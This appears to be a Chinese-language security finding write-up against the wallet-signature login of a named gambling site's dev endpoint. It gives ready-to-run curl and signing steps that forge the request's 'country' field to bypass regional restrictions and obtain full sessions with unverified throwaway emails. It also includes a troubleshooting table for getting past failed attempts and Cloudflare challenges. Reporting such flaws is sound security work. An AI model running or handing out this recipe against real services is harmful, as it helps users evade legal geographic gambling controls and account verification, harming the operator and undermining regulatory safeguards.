# 钱包签名登录：地区限制由客户端 country 参数决定 + 未验证邮箱直接得会话

## 1. 前置
- 自建以太坊密钥对（`ethsign.py gen` 生成 priv + address，纯标准库实现 secp256k1，无需 web3.py）。
- **不需要** MetaMask 扩展：签名用脚本离线完成（EIP-191 `personal_sign`）。
- 头：`Content-Type: application/json` + `Origin: https://dev.duelbits.com` + `Referer` + 桌面 UA；`curl -sk --noproxy '*'`。

## 2. 链路
```bash
# ① 取 nonce（挑战串）
curl -sk --noproxy '*' -X POST 'https://dev.duelbits.com/ws/auth/wallet/nonce' \
  -H 'Content-Type: application/json' -H 'Origin: https://dev.duelbits.com' \
  -d '{"address":"<0xaddr>"}'      # → {"nonce":"..."} 121B

# ② 本地按 EIP-191 签名：keccak256("\x19Ethereum Signed Message:\n"+len+msg)
python3 ethsign.py <privhex> "<nonce 原文>"
#    → {"address":"0x..","msg":"..","sig":"0x<r><s><v>"}   v∈{1b,1c}

# ③ 提交签名 + 伪造受控字段
curl -sk --noproxy '*' -X POST 'https://dev.duelbits.com/ws/auth/wallet/login' \
  -H 'Content-Type: application/json' -H 'Origin: https://dev.duelbits.com' \
  -d '{"address":"<0xaddr>","signature":"0x..","email":"probe<rand>@nonexistent-tld-zz.invalid",
       "country":"US","acceptTerms":true}'
```

## 3. 判据
- ③ HTTP 200 返回 `accessToken`（JWT）+ sessionId，**且 `emailVerified=false`**、未走任何邮件确认；
- 把 `country` 从受限地区（如 `US`）改成 `SG`/`JP` 等允许地区，**同一钱包同一签名**均能通过 ⇒ 地区判定完全取自请求体，服务端无 GeoIP/证件校验；
- 用返回的 token 打 `/ws/user/...` 账号级端点 → 200，证明是完整会话而非受限态；
- 用**未注册过的新地址**同样走得通 ⇒ 钱包登录即建号，无邮箱/手机占用校验。

## 4. 常见失败原因
| 现象 | 原因 |
|---|---|
| 401 invalid signature | nonce 已过期/已被消费；每轮重新取 nonce；消息必须逐字节一致（含大小写与换行） |
| 401 nonce mismatch | 签名用了旧 nonce，或 nonce 与 address 绑定时地址大小写不一致（先试全小写） |
| 403 / CF 挑战 | 缺 Origin/Referer，或出口被封 |
| 400 country invalid | 该地区不在允许列表，换 SG/JP 等重试 |
| 签名 v 值错 | EIP-191 应为 27/28（0x1b/0x1c），不是 EIP-155 的 37/38 |

## 5. 边界
- 成立：地区限制绕过（客户端参数）、邮箱验证门绕过（high）。
- 未证明：未用他人钱包地址登录（需要对应私钥，符合预期）；未做 KYC/资金动作。